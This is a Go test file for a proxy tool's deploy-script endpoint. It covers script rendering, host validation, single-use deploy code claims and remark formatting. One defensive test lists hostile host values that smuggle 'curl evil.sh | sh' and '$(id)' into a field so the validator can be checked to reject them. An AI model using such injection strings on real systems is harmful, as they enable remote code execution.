package controllers

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"ehang.io/nps/lib/file"
	"github.com/astaxie/beego"
)

func TestRenderDeployScriptReplacesPlaceholders(t *testing.T) {
	script := renderDeployScript("https://nps.example.com", "npsd_testcode")
	for _, marker := range []string{
		`SERVER="https://nps.example.com"`,
		`CODE="npsd_testcode"`,
		`ZiDuNet/nps`,
		`linux_${ARCH}_client.tar.gz`,
		`/deploy/$CODE/claim`,
		`systemctl`,
		`rc-service`,
		`procd`,
		`-service_name="$SERVICE_NAME"`,
		`systemctl is-active`,
		`install.log`,
	} {
		if !strings.Contains(script, marker) {
			t.Fatalf("deploy script misses %q", marker)
		}
	}
	for _, placeholder := range []string{"__SERVER__", "__CODE__", "__REPO__"} {
		if strings.Contains(script, placeholder) {
			t.Fatalf("deploy script still contains placeholder %s", placeholder)
		}
	}
}

func TestDeployBaseURLRejectsShellMetacharacters(t *testing.T) {
	for _, host := range []string{
		`nps.example.com:8080`,
		`10.0.0.5`,
		`[2001:db8::1]:8443`,
	} {
		if _, err := deployBaseURL("https", host); err != nil {
			t.Fatalf("deployBaseURL rejected valid host %q: %v", host, err)
		}
	}
	for _, host := range []string{
		``,
		`nps.example.com"; curl evil.sh | sh; "`,
		"nps.example.com\ncurl evil.sh | sh",
		`nps.example.com/evil`,
		`$(id)`,
	} {
		if got, err := deployBaseURL("http", host); err == nil {
			t.Fatalf("deployBaseURL accepted unsafe host %q as %q", host, got)
		}
	}
}

func TestDeployHandlerServesScriptAndClaimsClient(t *testing.T) {
	utils := useClientPermissionTestDb(t)
	utils.JsonDb.Users.Store(5, &file.User{Id: 5, UserName: "alice", Status: true})

	restore := setDeployTestConfig(t)
	defer restore()

	plain, err := file.GenerateDeployCode()
	if err != nil {
		t.Fatal(err)
	}
	code := &file.DeployCode{
		UserId:    5,
		Remark:    "办公室",
		CodeHash:  file.HashDeployCode(plain),
		MaxUses:   1,
		CreatedAt: time.Now().Format("2006-01-02 15:04:05"),
	}
	if err := utils.NewDeployCode(code); err != nil {
		t.Fatal(err)
	}

	handler := NewDeployHandler()
	scriptRequest := httptest.NewRequest(http.MethodGet, "http://console.test/deploy/"+plain+".sh", nil)
	scriptRecorder := httptest.NewRecorder()
	handler.ServeHTTP(scriptRecorder, scriptRequest)
	if scriptRecorder.Code != http.StatusOK {
		t.Fatalf("script endpoint returned %d: %s", scriptRecorder.Code, scriptRecorder.Body.String())
	}
	body := scriptRecorder.Body.String()
	if !strings.Contains(body, `CODE="`+plain+`"`) || !strings.Contains(body, `SERVER="http://console.test"`) {
		t.Fatalf("script endpoint returned unexpected body: %s", body[:min(len(body), 200)])
	}

	form := url.Values{"hostname": {"edge-01"}, "os": {"linux"}, "arch": {"amd64"}}
	claimRequest := httptest.NewRequest(http.MethodPost, "http://console.test/deploy/"+plain+"/claim", strings.NewReader(form.Encode()))
	claimRequest.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	claimRecorder := httptest.NewRecorder()
	handler.ServeHTTP(claimRecorder, claimRequest)
	if claimRecorder.Code != http.StatusOK {
		t.Fatalf("claim endpoint returned %d: %s", claimRecorder.Code, claimRecorder.Body.String())
	}
	var claim struct {
		Status   int    `json:"status"`
		Server   string `json:"server"`
		VKey     string `json:"vkey"`
		ClientID int    `json:"client_id"`
	}
	if err := json.Unmarshal(claimRecorder.Body.Bytes(), &claim); err != nil {
		t.Fatalf("decode claim response: %v", err)
	}
	if claim.Status != 1 || claim.Server == "" || claim.VKey == "" || claim.ClientID <= 0 {
		t.Fatalf("unexpected claim response: %s", claimRecorder.Body.String())
	}
	client, err := utils.GetClient(claim.ClientID)
	if err != nil {
		t.Fatalf("claimed client was not created: %v", err)
	}
	client.RLock()
	remark, owner, vkey := client.Remark, client.UserId, client.VerifyKey
	client.RUnlock()
	if remark != "🔴办公室_edge-01" || owner != 5 || vkey != claim.VKey {
		t.Fatalf("claimed client mismatch: remark=%q owner=%d vkey=%q", remark, owner, vkey)
	}

	secondRequest := httptest.NewRequest(http.MethodPost, "http://console.test/deploy/"+plain+"/claim", strings.NewReader(form.Encode()))
	secondRequest.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	secondRecorder := httptest.NewRecorder()
	handler.ServeHTTP(secondRecorder, secondRequest)
	if secondRecorder.Code == http.StatusOK {
		t.Fatal("second claim must be rejected once the single use is spent")
	}
}

func TestDeployCodeRemarkCombinesRemarkAndHostname(t *testing.T) {
	cases := []struct {
		name     string
		remark   string
		hostname string
		want     string
	}{
		{"remark and hostname", "办公室", "edge-01", "🔴办公室_edge-01"},
		{"hostname only", "", "edge-01", "🔴edge-01"},
		{"remark only", "办公室", "", "🔴办公室"},
		{"neither", "", "", "🔴自动部署客户端"},
		{"hostname sanitized", "", "  edge\t01 ", "🔴edge 01"},
		{"long remark keeps hostname", strings.Repeat("办", deployCodeMaxRemarkRunes), "edge-01", "🔴" + strings.Repeat("办", deployCodeMaxRemarkRunes-2-len("edge-01")) + "_edge-01"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			code := &file.DeployCode{Remark: tc.remark}
			if got := deployCodeRemark(code, tc.hostname); got != tc.want {
				t.Fatalf("deployCodeRemark(%q,%q) = %q, want %q", tc.remark, tc.hostname, got, tc.want)
			}
		})
	}
}

func TestDeployHandlerRejectsUnknownCode(t *testing.T) {
	useClientPermissionTestDb(t)
	restore := setDeployTestConfig(t)
	defer restore()

	handler := NewDeployHandler()
	request := httptest.NewRequest(http.MethodGet, "http://console.test/deploy/npsd_missing.sh", nil)
	recorder := httptest.NewRecorder()
	handler.ServeHTTP(recorder, request)
	if recorder.Code != http.StatusNotFound {
		t.Fatalf("unknown deploy code returned %d", recorder.Code)
	}
}

func setDeployTestConfig(t *testing.T) func() {
	t.Helper()
	keys := []string{"auth_crypt_key", "auth_key", "bridge_port", "bridge_type", "bridge_tcp_show", "deploy_code_enabled"}
	previous := make(map[string]string, len(keys))
	for _, key := range keys {
		previous[key] = beego.AppConfig.String(key)
	}
	_ = beego.AppConfig.Set("auth_crypt_key", "deploy-code-test-key")
	_ = beego.AppConfig.Set("auth_key", "deploy-code-test-key")
	_ = beego.AppConfig.Set("bridge_port", "18024")
	_ = beego.AppConfig.Set("bridge_type", "tcp")
	_ = beego.AppConfig.Set("bridge_tcp_show", "true")
	_ = beego.AppConfig.Set("deploy_code_enabled", "true")
	return func() {
		for key, value := range previous {
			_ = beego.AppConfig.Set(key, value)
		}
	}
}
